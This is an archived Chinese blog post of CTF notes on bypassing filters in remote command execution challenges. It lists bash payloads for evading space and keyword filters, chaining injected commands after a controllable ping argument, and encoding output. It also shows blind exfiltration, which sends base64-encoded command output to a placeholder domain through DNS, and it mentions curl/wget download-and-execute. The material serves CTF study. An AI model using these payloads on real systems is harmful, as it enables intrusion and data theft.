---
title: RCE Bypass 远程命令执行绕过技巧
author: leommxj
blog_name: Stop Here
blog_url: https://www.leommxj.com/
source_url: http://www.leommxj.com/2017/06/11/RCE-Bypass
published_at: '2017-06-11'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
- Sec
summary: 最近在几个ctf比赛中遇到好几次远程命令执行绕过的题，网上资料比较零散，做一下整理。
license: 版权归原作者所有
content_hash: sha256:e06e1260e777ec350b2a69cc58bbe65a9abbdca9286586cf9e21d8007c6d9c47
---

> **原文标题**：RCE Bypass 远程命令执行绕过技巧
> **作者 / 博客**：leommxj（[Stop Here](https://www.leommxj.com/)）
> **原文链接**：<http://www.leommxj.com/2017/06/11/RCE-Bypass>
> **发布日期**：2017-06-11 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

最近在几个ctf比赛中遇到好几次远程命令执行绕过的题，网上资料比较零散，做一下整理。

# Bypass

ctf中RCE的绕过主要是靠linux中bash命令的一些特性和用法，下面从几种不同的过滤情况说明.

## 过滤了空格

过滤空格的情况可以通过利用重定向符、IFS、其他字符代替、{,}等方法进行绕过

```bash
cat<>test.txt //重定向符
cat${IFS}text.txt //IFS
cat%09test.txt //其他字符代替
{cat,test.txt} //{,}
```

实际情况可能会比较复杂，比如过滤了空格和花括号，那样逗号和IFS的方法就不可行。或者过滤了逗号和重定向符，就利用IFS和%09。灵活运用。

## 过滤命令或特殊字符

如果过滤了某个命令，可以利用命令拼接、插入空字符串或者反单引号来绕过

```bash
//假设过滤了ls

a=l;b=s;$a$b //拼接

l''s //插入空字符串
l""s //也是插入空字符串

l``s //反单引号
```

这个也有很多灵活的变种，比如第一种拼接方法，如果过滤了分号，可以利用`%0a`及类似的字符来代替分号。

`a=l%0ab=s%0a$a$b`

有时候会遇到过滤文件名内容的，可以通过正则来绕过。比如flag在flag.php中但是句点被过滤了，可以构造
`cat fla*`
这种形式来绕过。

## 需要多条命令执行

常见于命令执行的可控位置在某个命令之后，比如`ping x.x.x.x`这个x.x.x.x可控。我们可以通过使用管道、逻辑运算符、分号以及刚才提过的%0a编码的回车来绕过

```bash
ping x.x.x.x|ls //管道
ping x.x.x.x;ls //分号

ping x.x.x.x&&ls //第一个命令执行返回值正常，第二个命令才执行
ping x.x.x.x||ls //如果第一个命令执行返回值正常，第二个命令就不执行了
```

## 限制回显

### 回显中有限制

某些特殊字符在输出的时候检测到了就会不回显,比如换行符。这种情况可以通过base64或者16进制等编码绕过。
`ls|base64`

### 无回显

无回显可以通过curl、ping、wget等命令与Cloudeye、eye.io等结合或者发起dns查询或者http请求来获取内容。
比如

```
ping `ls|base64`.xxxx.com
```

## 直接下载执行

有时候过滤了某些字符，但是可以直接curl或者wget到脚本执行。
这种如果过滤了句点可以尝试将ip转换成十六进制格式，但是需要放行`http://`
